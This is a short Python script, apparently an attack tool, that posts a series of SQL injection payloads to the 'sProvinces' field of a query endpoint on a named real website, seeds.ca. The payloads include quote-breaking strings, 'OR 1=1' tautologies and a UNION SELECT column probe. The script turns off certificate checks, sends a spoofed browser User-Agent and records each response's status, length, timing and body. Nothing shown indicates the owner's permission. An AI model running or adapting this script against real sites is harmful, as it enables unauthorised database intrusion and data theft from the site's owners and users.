import json,sys,time,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "K"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
def call(extra,timeout=40):
    d={"qcmd":"srcSources","qfmt":"json"}; d.update(extra)
    t=time.time()
    try: r=S.post(B,data=d,timeout=timeout,verify=False)
    except Exception as e: return {"err":str(e)[:100]}
    return {"s":r.status_code,"len":len(r.text),"dt":round(time.time()-t,2),"body":r.text[:600]}
T={
"K":[("v1","ON')"),("v2","ON'))"),("v3","ON')) AND 1=1"),("v4","ON')) OR 1=1"),
     ("v5","ON') OR 1=1-- -"),("v6","ON' OR '1'='1"),("v7","ON') OR ('1'='1"),("v8","ON')) UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- -"),
     ("v9","ON')) AND 1=2")],
}
out={"slice":sl,"res":{}}
for tag,v in T[sl]:
    rec=call({"sProvinces":v}); out["res"][tag]={"v":v,**rec}
    log("REQ",tag,"v=",v,rec.get("s"),rec.get("len"),"|",(rec.get("body") or rec.get("err"))[:120].replace("\n"," "))
json.dump(out,open("seeds7_out_%s.json"%sl,"w"),indent=1); log("DONE")
